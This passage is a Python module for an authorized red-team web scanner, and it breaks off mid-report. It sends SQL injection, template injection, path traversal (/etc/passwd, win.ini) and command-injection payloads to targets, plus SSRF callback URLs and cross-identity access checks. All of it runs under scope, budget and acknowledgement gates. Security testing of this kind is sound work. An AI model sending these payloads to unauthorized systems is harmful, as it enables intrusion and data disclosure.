#!/usr/bin/env python3
"""授权红队主动验证：非破坏性注入、越权差分与 OAST 回连。

执行模型刻意保持窄面：载荷来自固定目录、方法只有 GET/HEAD/POST、每次
请求单独建连（不共享 Cookie）、不跟随重定向、不主动访问回调地址。所有
结论只到 CANDIDATE，确认必须由宿主的 verify/confirm 门完成。
"""

from __future__ import annotations

import hashlib
import http.client
import json
import ssl
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Iterable, Mapping
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from core.blackbox.authorization import Authorization, Identity
from core.blackbox.contracts import (
    MAX_BODY_BYTES,
    SCHEMA_REDTEAM_ORACLE,
    SCHEMA_REDTEAM_REPORT,
    BlackboxBlocked,
    BlackboxError,
    canonical_json,
    sha256_bytes,
    sha256_payload,
    sha256_text,
    stable_id,
    utc_now,
    validate_redteam_oracle,
    validate_redteam_plan,
    validate_redteam_report,
)
from core.blackbox.fsutil import read_json, write_json
from core.blackbox.oast import (
    LocalOastServer,
    callback_url,
    new_token,
    read_user_callback_hits,
)
from core.blackbox.redact import redact_body, redact_url
from core.probes.web_probe import WebDynamicProbe

MAX_REQUEST_TIMEOUT = 5.0
MIN_REMAINING_SECONDS = 0.5
TIME_DELTA_SECONDS = 2.5
BASELINE_SPREAD_LIMIT = 1.5
SQLI_TIME_PAYLOADS = 2
CONTROL_VALUE = "bugx-control-1"
SSTI_PRODUCT = "23757"
TRAVERSAL_SIGNATURES = ("root:x:0:0", "[extensions]", "[fonts]")
AUTH_PAGE_MARKERS = (
    "login", "sign in", "signin", "log in", "unauthorized", "forbidden",
    "access denied", "please log in", "请登录", "未授权", "无权限",
)
DB_ERROR_SIGNATURES = WebDynamicProbe.DATABASE_ERROR_SIGNATURES

PAYLOADS: dict[str, tuple[str, ...]] = {
    "sqli_error": ("'", '"', "')", "1' AND '1'='2"),
    "sqli_time": (
        "1' AND SLEEP(3)-- ",
        "1;SELECT pg_sleep(3)--",
    )[:SQLI_TIME_PAYLOADS],
    "ssti": ("{{7919*3}}", "${7919*3}", "<%= 7919 * 3 %>"),
    "path_traversal": (
        "../../../../etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "..\\..\\..\\..\\windows\\win.ini",
    ),
}

CWE_BY_CLASS = {
    "sqli_error": "CWE-89",
    "sqli_time": "CWE-89",
    "ssti": "CWE-1336",
    "path_traversal": "CWE-22",
    "cmdi_echo": "CWE-78",
    "oast_ssrf": "CWE-918",
    "authz_diff": "CWE-284",
}
TITLE_BY_CLASS = {
    "sqli_error": "Error-based SQL injection",
    "sqli_time": "Time-based SQL injection",
    "ssti": "Server-side template injection",
    "path_traversal": "Path traversal",
    "cmdi_echo": "Command injection (echo marker)",
    "oast_ssrf": "Server-side request forgery (callback)",
    "authz_diff": "Authorization boundary bypass",
}
SEVERITY_BY_CLASS = {
    "sqli_error": "high",
    "sqli_time": "high",
    "ssti": "high",
    "path_traversal": "high",
    "cmdi_echo": "critical",
    "oast_ssrf": "high",
    "authz_diff": "high",
}


@dataclass
class Observation:
    identity: str
    method: str
    url: str
    payload_class: str
    payload: str
    headers: dict[str, str]
    body: bytes
    status: int
    response_headers: dict[str, str]
    response_body: bytes
    duration_ms: float
    signal: str
    error: str | None = None

    def as_contract(self, seq: int, scrubber: Any) -> dict[str, Any]:
        digest, preview = redact_body(self.response_body)
        preview = scrubber.text(preview or "")[:4096] or None
        request_digest = sha256_bytes(self.body)
        return {
            "seq": seq,
            "identity": self.identity,
            "method": self.method,
            "url": scrubber.text(redact_url(self.url)),
            "payload_class": self.payload_class,
            "payload_sha256": sha256_text(self.payload),
            "request_headers": scrubber.headers(self.headers),
            "request_body_sha256": request_digest,
            "status": int(self.status),
            "response_body_sha256": digest,
            "response_preview": preview,
            "duration_ms": round(float(self.duration_ms), 3),
            "signal": self.signal[:128],
        }


@dataclass
class CheckResult:
    check_id: str
    kind: str
    verdict: str = "UNVERIFIED"
    reason: str = ""
    observations: list[Observation] = field(default_factory=list)
    finding: dict[str, Any] | None = None
    expected: str = ""
    observed: str = ""
    payload_class: str = ""


def _median(values: Iterable[float]) -> float:
    ordered = sorted(values)
    if not ordered:
        return 0.0
    middle = len(ordered) // 2
    if len(ordered) % 2:
        return ordered[middle]
    return (ordered[middle - 1] + ordered[middle]) / 2.0


def _contains_db_error(body: bytes) -> bool:
    text = body[:MAX_BODY_BYTES].decode("utf-8", errors="replace").lower()
    return any(signature in text for signature in DB_ERROR_SIGNATURES)


def _contains_any(body: bytes, needles: Iterable[str]) -> bool:
    text = body[:MAX_BODY_BYTES].decode("utf-8", errors="replace").lower()
    return any(needle.lower() in text for needle in needles)


def _looks_like_auth_page(body: bytes) -> bool:
    return _contains_any(body[:8192], AUTH_PAGE_MARKERS)


def _build_url(target: str, path: str, query: Mapping[str, str] | None) -> str:
    parsed = urlsplit(target)
    base = f"{parsed.scheme}://{parsed.netloc}"
    pairs = list(parse_qsl(parsed.query, keep_blank_values=True))
    pairs.extend((str(key), str(value)) for key, value in (query or {}).items())
    query_text = urlencode(pairs, doseq=True)
    return urlunsplit((parsed.scheme, parsed.netloc, path, query_text, ""))


def _request_layers(
    method: str,
    url: str,
    identity: Identity,
    *,
    payload: str | None,
    location: str,
    param: str | None,
    timeout: float,
) -> tuple[str, dict[str, str], bytes]:
    parsed = urlsplit(url)
    pairs = list(parse_qsl(parsed.query, keep_blank_values=True))
    body = b""
    headers = {"Accept-Encoding": "identity", "Connection": "close"}
    headers.update(identity.headers)
    if payload is not None and param is not None:
        if location == "query":
            pairs = [(key, value) for key, value in pairs if key != param]
            pairs.append((param, payload))
        elif location == "form":
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            body = urlencode({param: payload}).encode("utf-8")
        elif location == "json":
            headers["Content-Type"] = "application/json"
            body = json.dumps({param: payload}, ensure_ascii=False).encode("utf-8")
        else:
            raise BlackboxError(f"unsupported payload location: {location}")
    query_text = urlencode(pairs, doseq=True)
    final = urlunsplit((parsed.scheme, parsed.netloc, parsed.path, query_text, ""))
    return final, headers, body


def _send(
    method: str,
    url: str,
    headers: Mapping[str, str],
    body: bytes,
    *,
    timeout: float,
) -> tuple[int, dict[str, str], bytes, float, str | None]:
    parsed = urlsplit(url)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise BlackboxError(f"unsupported request URL: {url}")
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    path = parsed.path or "/"
    if parsed.query:
        path = f"{path}?{parsed.query}"
    started = time.monotonic()
    connection: http.client.HTTPConnection
    try:
        if parsed.scheme == "https":
            connection = http.client.HTTPSConnection(
                parsed.hostname, port, timeout=timeout,
                context=ssl.create_default_context(),
            )
        else:
            connection = http.client.HTTPConnection(parsed.hostname, port, timeout=timeout)
        try:
            connection.request(method, path, body=body or None, headers=dict(headers))
            response = connection.getresponse()
            data = response.read(MAX_BODY_BYTES)
            response_headers = dict(list(response.getheaders())[:64])
            return response.status, response_headers, data, (time.monotonic() - started) * 1000.0, None
        finally:
            connection.close()
    except (http.client.HTTPException, OSError, ssl.SSLError, ValueError) as exc:
        return 0, {}, b"", (time.monotonic() - started) * 1000.0, type(exc).__name__


def _timeout_for(deadline: float) -> float:
    remaining = deadline - time.monotonic()
    if remaining < MIN_REMAINING_SECONDS:
        raise BlackboxBlocked("redteam execution deadline exceeded")
    return min(MAX_REQUEST_TIMEOUT, remaining)


def _oracle_reference(oracle_path: Path, check_id: str, project_root: Path) -> str:
    resolved = oracle_path.resolve()
    if resolved == project_root or project_root in resolved.parents:
        prefix = resolved.relative_to(project_root).as_posix()
    else:
        prefix = str(resolved)
    return f"{prefix}#{check_id}"


def _evidence_reference(report_path: Path, project_root: Path) -> str:
    resolved = report_path.resolve()
    if resolved == project_root or project_root in resolved.parents:
        return resolved.relative_to(project_root).as_posix()
    return str(resolved)


def _finding(
    *,
    check_id: str,
    kind: str,
    payload_class: str,
    method: str,
    path: str,
    payload: str,
    report_ref: str,
    plan_path: str,
    authorization_path: str,
    out_dir: str,
    reason: str,
) -> dict[str, Any]:
    fingerprint = stable_id(
        "RT",
        {
            "check": check_id,
            "kind": kind,
            "class": payload_class,
            "method": method,
            "path": path,
        },
    )
    return {
        "fingerprint": fingerprint,
        "title": f"{TITLE_BY_CLASS[payload_class]} at {method} {path}",
        "severity": SEVERITY_BY_CLASS[payload_class],
        "cwe": CWE_BY_CLASS[payload_class],
        "root_cause": reason[:2048],
        "evidence_paths": [report_ref],
        "poc_cmd": (
            f"python3 core/blackbox/cli.py redteam --plan {plan_path} "
            f"--authorization {authorization_path} --execute --acknowledged --out {out_dir}"
        )[:4096],
        "poc_input": payload[:4096],
        "poc_negative_input": CONTROL_VALUE,
    }


class _Runner:
    def __init__(
        self,
        *,
        plan: Mapping[str, Any],
        authorization: Authorization,
        out_dir: Path,
        project_root: Path,
        deadline: float,
    ):
        self.plan = plan
        self.authorization = authorization
        self.out_dir = out_dir
        self.project_root = project_root
        self.deadline = deadline
        self.budget = self._budget()
        self.observations: list[Observation] = []
        self.buffer: list[Observation] = []
        self.requests_sent = 0
        self.oast: LocalOastServer | None = None

    def _budget(self) -> Any:
        from core.blackbox.authorization import RequestBudget, RateLimiter

        self.limiter = RateLimiter(self.authorization.rate_per_second)
        return RequestBudget(self.authorization.max_requests)

    def send(
        self,
        *,
        method: str,
        url: str,
        identity: Identity,
        payload: str,
        payload_class: str,
        body: bytes = b"",
        headers: Mapping[str, str] | None = None,
        signal: str = "none",
    ) -> Observation:
        self.authorization.require_scope(method, url)
        self.budget.consume()
        self.limiter.wait(self.deadline)
        timeout = _timeout_for(self.deadline)
        status, response_headers, response_body, duration_ms, error = _send(
            method, url, headers or {}, body, timeout=timeout,
        )
        self.requests_sent += 1
        observation = Observation(
            identity=identity.name,
            method=method,
            url=url,
            payload_class=payload_class,
            payload=payload,
            headers=dict(headers or {}),
            body=body,
            status=status,
            response_headers=response_headers,
            response_body=response_body,
            duration_ms=duration_ms,
            signal="network_error" if error else signal,
            error=error,
        )
        self.observations.append(observation)
        self.buffer.append(observation)
        return observation

    def oast_server(self) -> LocalOastServer:
        if self.oast is None:
            self.oast = LocalOastServer()
        return self.oast

    def close(self) -> None:
        if self.oast is not None:
            self.oast.close()
            self.oast = None


def _check_allowed(plan: Mapping[str, Any], authorization: Authorization) -> None:
    allowed = authorization.allowed_checks
    for check in plan["checks"]:
        if check["kind"] == "injection":
            for payload_class in check["classes"]:
                if payload_class not in allowed:
                    raise BlackboxError(
                        f"payload class {payload_class} is not allowed by the authorization"
                    )
        elif check["kind"] not in allowed:
            raise BlackboxError(
                f"check kind {check['kind']} is not allowed by the authorization"
            )


def _validate_bindings(plan: Mapping[str, Any], authorization: Authorization) -> None:
    """dry-run 也必须校验身份、方法、路径与作用域，避免“计划能过、执行才炸”。"""
    identities = authorization.identities
    for check in plan["checks"]:
        if check["kind"] == "authz_diff":
            for name in check["expect"]:
                if name not in identities:
                    raise BlackboxError(f"plan references an unknown identity: {name}")
        elif check["identity"] not in identities:
            raise BlackboxError(f"plan references an unknown identity: {check['identity']}")
        url = _build_url(plan["target"], check["path"], _base_query(check))
        authorization.require_scope(check["method"], url)


def _base_query(check: Mapping[str, Any]) -> dict[str, str]:
    return dict(check.get("query") or {})


def _run_sqli_error(
    runner: _Runner,
    check: Mapping[str, Any],
    identity: Identity,
    base_url: str,
) -> CheckResult:
    result = CheckResult(check["id"], check["kind"], expected="unique DB error signature", observed="")
    baseline_url, baseline_headers, baseline_body = _request_layers(
        check["method"], base_url, identity,
        payload=CONTROL_VALUE, location=check["location"], param=check["param"],
        timeout=MAX_REQUEST_TIMEOUT,
    )
    baseline = runner.send(
        method=check["method"], url=baseline_url, identity=identity,
        payload=CONTROL_VALUE, payload_class="sqli_error",
        body=baseline_body, headers=baseline_headers, signal="baseline",
    )
    if baseline.error:
        result.verdict = "BLOCKED"
        result.reason = f"baseline request failed: {baseline.error}"
        return result
    if _contains_db_error(baseline.response_body):
        result.verdict = "UNVERIFIED"
        result.reason = "baseline response already contains a database error signature"
        return result
    hits: list[Observation] = []
    network_errors = 0
    for payload in PAYLOADS["sqli_error"]:
        url, headers, body = _request_layers(
            check["method"], base_url, identity,
            payload=payload, location=check["location"], param=check["param"],
            timeout=MAX_REQUEST_TIMEOUT,
        )
        observation = runner.send(
            method=check["method"], url=url, identity=identity,
            payload=payload, payload_class="sqli_error", body=body,
            headers=headers, signal="sqli_error_signature",
        )
        if observation.error:
            network_errors += 1
            continue
        if _contains_db_error(observation.response_body):
            hits.append(observation)
    if hits:
        result.verdict = "CANDIDATE"
        result.reason = "payload responses leak database error signatures absent from the baseline"
        result.observed = "database error signature"
        return result
    if network_errors == len(PAYLOADS["sqli_error"]):
        result.verdict = "BLOCKED"
        result.reason = "all injection requests failed at the network layer"
    elif network_errors:
        result.verdict = "UNVERIFIED"
        result.reason = "some injection requests failed at the network layer"
    else:
        result.verdict = "NEGATIVE"
        result.reason = "no database error signature difference observed"
    return result


def _run_sqli_time(
    runner: _Runner,
    check: Mapping[str, Any],
    identity: Identity,
    base_url: str,
) -> CheckResult:
    result = CheckResult(check["id"], check["kind"], expected="stable time delta >= 2.5s", observed="")
    baseline_durations: list[float] = []
    for _ in range(3):
        url, headers, body = _request_layers(
            check["method"], base_url, identity,
            payload=CONTROL_VALUE, location=check["location"], param=check["param"],
            timeout=MAX_REQUEST_TIMEOUT,
        )
        observation = runner.send(
            method=check["method"], url=url, identity=identity,
            payload=CONTROL_VALUE, payload_class="sqli_time", body=body,
            headers=headers, signal="baseline",
        )
        if observation.error:
            result.verdict = "BLOCKED"
            result.reason = f"baseline request failed: {observation.error}"
            return result
        baseline_durations.append(observation.duration_ms)
    baseline_median = _median(baseline_durations)
    if max(baseline_durations) - min(baseline_durations) > BASELINE_SPREAD_LIMIT * 1000.0:
        result.verdict = "UNVERIFIED"
        result.reason = "baseline latency spread is too high for a timing oracle"
        return result
    confirmed: list[float] = []
    ambiguous = False
    attempted = 0
    network_errors = 0
    for payload in PAYLOADS["sqli_time"]:
        deltas: list[float] = []
        for _ in range(2):
            attempted += 1
            url, headers, body = _request_layers(
                check["method"], base_url, identity,
                payload=payload, location=check["location"], param=check["param"],
                timeout=MAX_REQUEST_TIMEOUT,
            )
            observation = runner.send(
                method=check["method"], url=url, identity=identity,
                payload=payload, payload_class="sqli_time", body=body,
                headers=headers, signal="time_delta",
            )
            if observation.error:
                network_errors += 1
                continue
            deltas.append(observation.duration_ms - baseline_median)
        if len(deltas) == 2 and all(delta >= TIME_DELTA_SECONDS * 1000.0 for delta in deltas):
            confirmed.extend(deltas)
        elif deltas and max(deltas) >= TIME_DELTA_SECONDS * 1000.0:
            ambiguous = True
    if confirmed:
        result.verdict = "CANDIDATE"
        result.reason = "payload latency delta is stable and exceeds the baseline by >= 2.5s"
        result.observed = f"median delta {_median(confirmed) / 1000.0:.2f}s"
        return result
    if attempted and network_errors == attempted:
        result.verdict = "BLOCKED"
        result.reason = "all timing payload requests failed at the network layer"
        return result
    if ambiguous or network_errors:
        result.verdict = "UNVERIFIED"
        result.reason = "timing observations are unstable, incomplete or failed at the network layer"
        return result
    result.verdict = "NEGATIVE"
    result.reason = "no stable timing delta observed"
    return result


def _run_marker_class(
    runner: _Runner,
    check: Mapping[str, Any],
    identity: Identity,
    base_url: str,
    *,
    payload_class: str,
    payloads: Iterable[str],
    signal: str,
    matcher: Any,
    reason: str,
) -> CheckResult:
    result = CheckResult(check["id"], check["kind"], expected=reason, observed="")
    baseline_url, baseline_headers, baseline_body = _request_layers(
        check["method"], base_url, identity,
        payload=CONTROL_VALUE, location=check["location"], param=check["param"],
        timeout=MAX_REQUEST_TIMEOUT,
    )
    baseline = runner.send(
        method=check["method"], url=baseline_url, identity=identity,
        payload=CONTROL_VALUE, payload_class=payload_class, body=baseline_body,
        headers=baseline_headers, signal="baseline",
    )
    if baseline.error:
        result.verdict = "BLOCKED"
        result.reason = f"baseline request failed: {baseline.error}"
        return result
    if matcher(baseline.response_body):
        result.verdict = "UNVERIFIED"
        result.reason = "baseline response already matches the oracle"
        return result
    matched = False
    network_errors = 0
    attempted = 0
    for payload in payloads:
        attempted += 1
        url, headers, body = _request_layers(
            check["method"], base_url, identity,
            payload=payload, location=check["location"], param=check["param"],
            timeout=MAX_REQUEST_TIMEOUT,
        )
        observation = runner.send(
            method=check["method"], url=url, identity=identity,
            payload=payload, payload_class=payload_class, body=body,
            headers=headers, signal=signal,
        )
        if observation.error:
            network_errors += 1
            continue
        if matcher(observation.response_body):
            matched = True
    if matched:
        result.verdict = "CANDIDATE"
        result.reason = reason
        result.observed = signal
    elif attempted and network_errors == attempted:
        result.verdict = "BLOCKED"
        result.reason = "all payload requests failed at the network layer"
    elif network_errors:
        result.verdict = "UNVERIFIED"
        result.reason = "some payload requests failed at the network layer"
    else:
        result.verdict = "NEGATIVE"
        result.reason = "no payload response matched the oracle"
    return result


def _run_authz(
    runner: _Runner,
    check: Mapping[str, Any],
    identities: Mapping[str, Identity],
    url: str,
) -> CheckResult:
    result = CheckResult(check["id"], check["kind"], expected="declared allow/deny matrix", observed="")
    outcomes: dict[str, str] = {}
    candidate = False
    ambiguous = False
    network_errors = 0
    for name, expected in check["expect"].items():
        identity = identities[name]
        headers = {"Accept-Encoding": "identity", "Connection": "close"}
        headers.update(identity.headers)
        observation = runner.send(
            method=check["method"], url=url, identity=identity,
            payload="", payload_class="authz", headers=headers, signal="authz_match",
        )
        if observation.error:
            network_errors += 1
            outcomes[name] = "network_error"
            continue
        status = observation.status
        if 200 <= status < 300:
            if expected == "allow":
                outcomes[name] = "allow"
            elif _looks_like_auth_page(observation.response_body):
                outcomes[name] = "ambiguous_allow"
                ambiguous = True
            else:
                outcomes[name] = "deny_violated"
                candidate = True
        elif status in {401, 403}:
            outcomes[name] = "deny"
            if expected == "allow":
                ambiguous = True
        elif 300 <= status < 400:
            location = str(observation.response_headers.get("Location") or observation.response_headers.get("location") or "").lower()
            if any(marker in location for marker in ("login", "signin", "sign-in")):
                outcomes[name] = "deny"
                if expected == "allow":
                    ambiguous = True
            else:
                outcomes[name] = f"status_{status}"
                ambiguous = True
        else:
            outcomes[name] = f"status_{status}"
            ambiguous = True
    result.observed = canonical_json(outcomes)
    if candidate:
        result.verdict = "CANDIDATE"
        result.reason = "a low-privilege identity received a 2xx response where the plan expects deny"
        return result
    if network_errors == len(check["expect"]):
        result.verdict = "BLOCKED"
        result.reason = "all identity requests failed at the network layer"
        return result
    if ambiguous or network_errors:
        result.verdict = "UNVERIFIED"
        result.reason = "authorization observations are ambiguous, incomplete or differ from the declared matrix"
        return result
    result.verdict = "NEGATIVE"
    result.reason = "all identity observations match the declared allow/deny matrix"
    return result


def _run_oast(
    runner: _Runner,
    check: Mapping[str, Any],
    identity: Identity,
    base_url: str,
) -> CheckResult:
    result = CheckResult(check["id"], check["kind"], expected="callback hit with unique token", observed="")
    token = new_token()
    if runner.authorization.callback.mode == "local":
        callback = callback_url(runner.oast_server().base_url, token)
    else:
        callback = callback_url(str(runner.authorization.callback.base_url), token)
    url, headers, body = _request_layers(
        check["method"], base_url, identity,
        payload=callback, location=check["location"], param=check["param"],
        timeout=MAX_REQUEST_TIMEOUT,
    )
    started = time.time()
    observation = runner.send(
        method=check["method"], url=url, identity=identity,
        payload=callback, payload_class="oast", body=body,
        headers=headers, signal="oast_hit",
    )
    if observation.error:
        result.verdict = "BLOCKED"
        result.reason = f"callback payload request failed: {observation.error}"
        return result
    wait_s = float(check["wait_s"])
    if runner.authorization.callback.mode == "local":
        hits = runner.oast_server().wait_for(token, wait_s, runner.deadline)
    else:
        wait_s = min(wait_s, max(0.0, runner.deadline - time.monotonic()))
        if wait_s > 0:
            time.sleep(wait_s)
        hits = read_user_callback_hits(
            runner.authorization.callback.hits_path, token, since=started,
        )
    if hits:
        hit = hits[0]
        result.verdict = "CANDIDATE"
        result.reason = "the target performed a callback to the authorized OAST endpoint"
        result.observed = f"{hit.method} {hit.path}"
        hit_observation = Observation(
            identity=identity.name,
            method=hit.method if hit.method in {"GET", "HEAD", "POST"} else "GET",
            url=callback,
            payload_class="oast",
            payload=token,
            headers={},
            body=b"",
            status=204,
            response_headers={},
            response_body=b"",
            duration_ms=0.0,
            signal="oast_hit",
        )
        runner.observations.append(hit_observation)
        runner.buffer.append(hit_observation)
        return result
    result.verdict = "UNVERIFIED"
    result.reason = "no callback hit was observed within the wait window; absence is not proof"
    return result


def _execute_check(
    runner: _Runner,
    check: Mapping[str, Any],
    identities: Mapping[str, Identity],
    plan_target: str,
) -> CheckResult:
    runner.buffer = []

    def finish(result: CheckResult) -> CheckResult:
        result.observations = list(runner.buffer)
        return result

    base_url = _build_url(plan_target, check["path"], _base_query(check))
    method = check["method"]
    runner.authorization.require_scope(method, base_url)
    if check["kind"] == "authz_diff":
        for name in check["expect"]:
            if name not in identities:
                raise BlackboxError(f"plan references an unknown identity: {name}")
        result = _run_authz(runner, check, identities, base_url)
        result.payload_class = "authz_diff"
        return finish(result)
    if check["kind"] == "oast_ssrf":
        if check["identity"] not in identities:
            raise BlackboxError(f"plan references an unknown identity: {check['identity']}")
        result = _run_oast(runner, check, identities[check["identity"]], base_url)
        result.payload_class = "oast_ssrf"
        return finish(result)
    if check["identity"] not in identities:
        raise BlackboxError(f"plan references an unknown identity: {check['identity']}")
    identity = identities[check["identity"]]
    result: CheckResult | None = None
    for payload_class in check["classes"]:
        if payload_class == "sqli_error":
            current = _run_sqli_error(runner, check, identity, base_url)
        elif payload_class == "sqli_time":
            current = _run_sqli_time(runner, check, identity, base_url)
        elif payload_class == "ssti":
            current = _run_marker_class(
                runner, check, identity, base_url,
                payload_class="ssti", payloads=PAYLOADS["ssti"],
                signal="ssti_math",
                matcher=lambda body: SSTI_PRODUCT in body[:MAX_BODY_BYTES].decode("utf-8", errors="replace"),
                reason="template expression evaluated to the unique arithmetic product",
            )
        elif payload_class == "path_traversal":
            current = _run_marker_class(
                runner, check, identity, base_url,
                payload_class="path_traversal", payloads=PAYLOADS["path_traversal"],
                signal="traversal_signature",
                matcher=lambda body: _contains_any(body, TRAVERSAL_SIGNATURES),
                reason="traversal payload returned a known system file signature",
            )
        elif payload_class == "cmdi_echo":
            token = f"BUGX{new_token()}"
            current = _run_marker_class(
                runner, check, identity, base_url,
                payload_class="cmdi_echo",
                payloads=(f"; echo {token}", f"&& echo {token}", f"`echo {token}`"),
                signal="cmdi_token",
                matcher=lambda body: token in body[:MAX_BODY_BYTES].decode("utf-8", errors="replace"),
                reason="command marker was echoed back by the target",
            )
        else:
            raise BlackboxError(f"unsupported payload class: {payload_class}")
        rank = {"NEGATIVE": 0, "UNVERIFIED": 1, "BLOCKED": 2, "CANDIDATE": 3}
        if result is None:
            result = current
            result.payload_class = payload_class
        elif rank[current.verdict] > rank[result.verdict]:
            result.verdict = current.verdict
            result.reason = current.reason
            result.observed = current.observed
            result.expected = f"{result.expected}; {current.expected}"
            result.payload_class = payload_class
        if result.verdict == "CANDIDATE":
            break
    assert result is not None
    return finish(result)


def run_redteam(
    plan_path: str | Path,
    *,
    authorization_path: str | Path,
    out_dir: str | Path,
    execute: bool = False,
    acknowledged: bool = False,
    deadline_s: float = 60.0,
    project_root: str | Path | None = None,
) -> dict[str, Any]:
    """执行一次授权红队计划；默认 dry-run，只有 execute=True 才发包。"""
    if not 1 <= float(deadline_s) <= 60:
        raise BlackboxError("deadline_s must be within 1..60")
    root = Path(project_root).expanduser().resolve() if project_root else Path.cwd().resolve()
    plan = validate_redteam_plan(read_json(Path(plan_path).expanduser().resolve()))
    authorization = Authorization.load(
        authorization_path, project_root=root,
    )
    if execute and not acknowledged:
        raise BlackboxError("execute requires an explicit acknowledgement")
    if execute and not authorization.document["acknowledged"]:
        raise BlackboxBlocked("authorization is not acknowledged")
    _check_allowed(plan, authorization)
    parsed_target = urlsplit(plan["target"])
    if parsed_target.path not in ("", "/") or parsed_target.query or parsed_target.fragment:
        raise BlackboxError("plan.target must be a bare origin; put paths in checks")
    try:
        authorization.resolve_target(plan["target"])
        _validate_bindings(plan, authorization)
    except BlackboxBlocked as exc:
        raise BlackboxBlocked(f"plan is outside the authorization scope: {exc}") from exc

    directory = Path(out_dir).expanduser().resolve()
    directory.mkdir(parents=True, exist_ok=True)
    report_id = stable_id("RT", {"plan": plan["plan_id"], "target": plan["target"], "at": utc_now()})
    started_at = utc_now()
    deadline = time.monotonic() + float(deadline_s)
    runner = _Runner(
        plan=plan, authorization=authorization, out_dir=directory,
        project_root=root, deadline=deadline,
    )
    identities = authorization.identities
    results: list[CheckResult] = []
    budget_stop: str | None = None
    env_coord = None
    if execute:
        try:
            from core.cloud_sync.campaign_client import is_campaign_enabled, read_campaign_binding, resolve_active_state_path
            from core.cloud_sync.campaign_doc023 import TargetEnvCoordinator, is_shared_remote_target

            if is_campaign_enabled() and is_shared_remote_target(plan["target"]):
                sp = resolve_active_state_path(root)
                binding = read_campaign_binding(sp) if sp is not None else None
                if binding:
                    env_coord = TargetEnvCoordinator(
                        campaign_id=str(binding["campaign_id"]),
                        device_id=str(binding["device_id"]),
                        participant_id=str(binding["participant_id"]),
                        target_url=plan["target"],
                    )
        except Exception:
            env_coord = None
    try:
        for check in plan["checks"]:
            if not execute:
                results.append(CheckResult(
                    check["id"], check["kind"], verdict="UNVERIFIED",
                    reason="dry-run: no request was sent",
                    expected="not executed", observed="dry_run",
                ))
                continue
            if budget_stop:
                results.append(CheckResult(
                    check["id"], check["kind"], verdict="UNVERIFIED",
                    reason=budget_stop,
                    expected="not executed", observed="budget or deadline exhausted",
                ))
                continue
            sig_hash = None
            if env_coord is not None and env_coord.enabled:
                from core.cloud_sync.campaign_doc023 import compute_fuzz_sig_hash

                sig_hash = compute_fuzz_sig_hash(
                    method=str(check.get("method") or "GET"),
                    route_template=str(check.get("path") or check.get("kind") or ""),
                    param_names=check.get("params") or [],
                    probe_family=str(check.get("kind") or "redteam"),
                    vector_id=str(check.get("id") or ""),
                )
                claimable, _ = env_coord.filter_fuzz_batch([sig_hash], mode="claim")
                if sig_hash not in claimable:
                    results.append(CheckResult(
                        check["id"], check["kind"], verdict="UNVERIFIED",
                        reason="cloud_fuzz_dedup_skipped",
                        expected="dedup_remote", observed="skipped_duplicate",
                    ))
                    continue
                slot_id = str(check.get("identity") or "").strip()
                if slot_id:
                    slot_res = env_coord.claim_role_slot(slot_id)
                    if not slot_res.get("granted"):
                        results.append(CheckResult(
                            check["id"], check["kind"], verdict="BLOCKED",
                            reason="ENV_SLOT_BUSY",
                            expected="slot_granted", observed="slot_busy",
                        ))
                        continue
                wait_s = env_coord.limiter.acquire()
                if wait_s > 0:
                    time.sleep(min(wait_s, 1.0))
            try:
                result = _execute_check(runner, check, identities, plan["target"])
                if env_coord is not None and sig_hash:
                    env_coord.filter_fuzz_batch([sig_hash], mode="complete")
            except BlackboxBlocked as exc:
                message = str(exc)
                if "budget" in message or "deadline" in message:
                    budget_stop = message
                    verdict = "UNVERIFIED"
                else:
                    verdict = "BLOCKED"
                result = CheckResult(
                    check["id"], check["kind"], verdict=verdict,
                    reason=message, expected="not executed", observed="blocked",
                )
            results.append(result)
    finally:
        if env_coord is not None:
            try:
                env_coord.release_all_slots()
            except Exception:
                pass
        runner.close()

    report_ref = _evidence_reference(directory / "redteam-report.json", root)
    oracle_path = directory / "redteam-oracle.json"
    checks: list[dict[str, Any]] = []
    findings: list[dict[str, Any]] = []
    for index, result in enumerate(results):
        check_spec = plan["checks"][index]
        observations = [
            observation.as_contract(position, authorization.scrubber)
            for position, observation in enumerate(result.observations)
        ]
        finding = None
        if execute and result.verdict == "CANDIDATE":
            payload_class = result.payload_class or (
                "authz_diff" if check_spec["kind"] == "authz_diff" else "oast_ssrf"
            )
            if payload_class == "authz_diff":
                payload = canonical_json(dict(check_spec.get("expect") or {}))
            elif payload_class == "oast_ssrf":
                payload = next(
                    (
                        observation.payload
                        for observation in result.observations
                        if observation.payload_class == "oast" and observation.signal == "oast_hit"
                    ),
                    CONTROL_VALUE,
                )
            else:
                payload = _candidate_payload(result.observations, payload_class)
            finding = _finding(
                check_id=result.check_id,
                kind=result.kind,
                payload_class=payload_class,
                method=check_spec["method"],
                path=check_spec["path"],
                payload=payload,
                report_ref=report_ref,
                plan_path=str(Path(plan_path).expanduser().resolve()),
                authorization_path=str(Path(authorization_path).expanduser().resolve()),
                out_dir=str(directory),
                reason=result.reason,
            )
            findings.append(finding)
        entry = {
            "id": result.check_id,
            "kind": result.kind,
            "verdict": result.verdict if execute else "UNVERIFIED",
            "reason": result.reason if execute else "dry-run: no request was sent",
            "oracle": {
                "tier": "invariant",
                "provenance": "runtime-invariant",
                "reference": _oracle_reference(oracle_path, result.check_id, root),
            },
            "observations": observations,
        }
        if finding is not None and execute:
            entry["finding"] = finding
        checks.append(entry)
    candidates = sum(1 for check in checks if check["verdict"] == "CANDIDATE")
    blocked = sum(1 for check in checks if check["verdict"] == "BLOCKED")
    unverified = sum(1 for check in checks if check["verdict"] == "UNVERIFIED")
    negative = sum(1 for check in checks if check["verdict"] == "NEGATIVE")
    if candidates:
        status = "FAIL"
    elif blocked:
        status = "BLOCKED"
    elif unverified:
        status = "UNVERIFIED"
    else:
        status = "PASS"
    report = {
        "schema_version": SCHEMA_REDTEAM_REPORT,
        "report_id": report_id,
        "mode": "execute" if execute else "dry_run",
        "target": plan["target"],
        "authorization_sha256": authorization.authorization_sha256,
        "plan_sha256": sha256_payload(dict(plan)),
        "engine": _engine_identity(),
        "started_at": started_at,
        "finished_at": utc_now(),
        "requests_sent": runner.requests_sent,
        "checks": checks,
        "summary": {
            "candidates": candidates,
            "negative": negative,
            "blocked": blocked,
            "unverified": unverified,
            "status": status,
